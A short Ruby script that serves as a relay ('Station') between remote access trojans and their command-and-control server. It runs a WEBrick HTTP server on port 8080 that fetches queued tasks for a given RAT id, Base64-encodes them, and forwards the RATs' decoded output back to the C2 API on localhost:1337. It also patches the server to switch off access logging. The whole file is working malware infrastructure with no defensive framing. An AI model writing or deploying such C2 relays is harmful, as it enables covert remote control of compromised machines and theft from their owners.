require 'uri'
require 'net/http'
require 'webrick'
include WEBrick

#comment the following patch to increase console logs
module WEBrick
  class HTTPServer
    def access_log(a, b, c)
      nil
    end
  end
end

#define a simple "Encryption" scheme. Base64 is used for testing
class Crypto
  require "base64"
  def enc(data)
    Base64.encode64(data)
  end

  def dec(data)
    Base64.decode64(data)
  end
end

server = WEBrick::HTTPServer.new :Port => 8080, :BindAddress => "0.0.0.0"

class RestServlet < HTTPServlet::AbstractServlet
  def initialize(*args)
    @crypto = Crypto.new
    super(*args)
  end
  def do_GET(req,res)
    #get the RAT ID from a GET param called 'id'
    rat = Hash[URI::decode_www_form(req.query_string)]["id"]
    #get task from C2
    uri = URI("http://localhost:1337/api/rats/#{rat}/get_task")
    task = Net::HTTP.get_response(uri)
    #send RAT the encrypted instruction
    #puts task.body
    res.body = @crypto.enc(task.body)
  end

  def do_POST(req,res)
    #decrypt the response from the RAT
    task_io = @crypto.dec(req.body).split(':')
    task_id = task_io[0]
    task_output = task_io[1]
    uri = URI("http://localhost:1337/api/tasks/#{task_id}/task_io")
    #send output to the C2 server
    post_response = Net::HTTP.post(uri, task_output)
    #send back Task I/O
    res.body = post_response.body
  end
end

#send all trafic to our servlet
server.mount('/', RestServlet)
#define a trap to exit on CTRL-C
trap 'INT' do server.shutdown end
#start the Station!
server.start
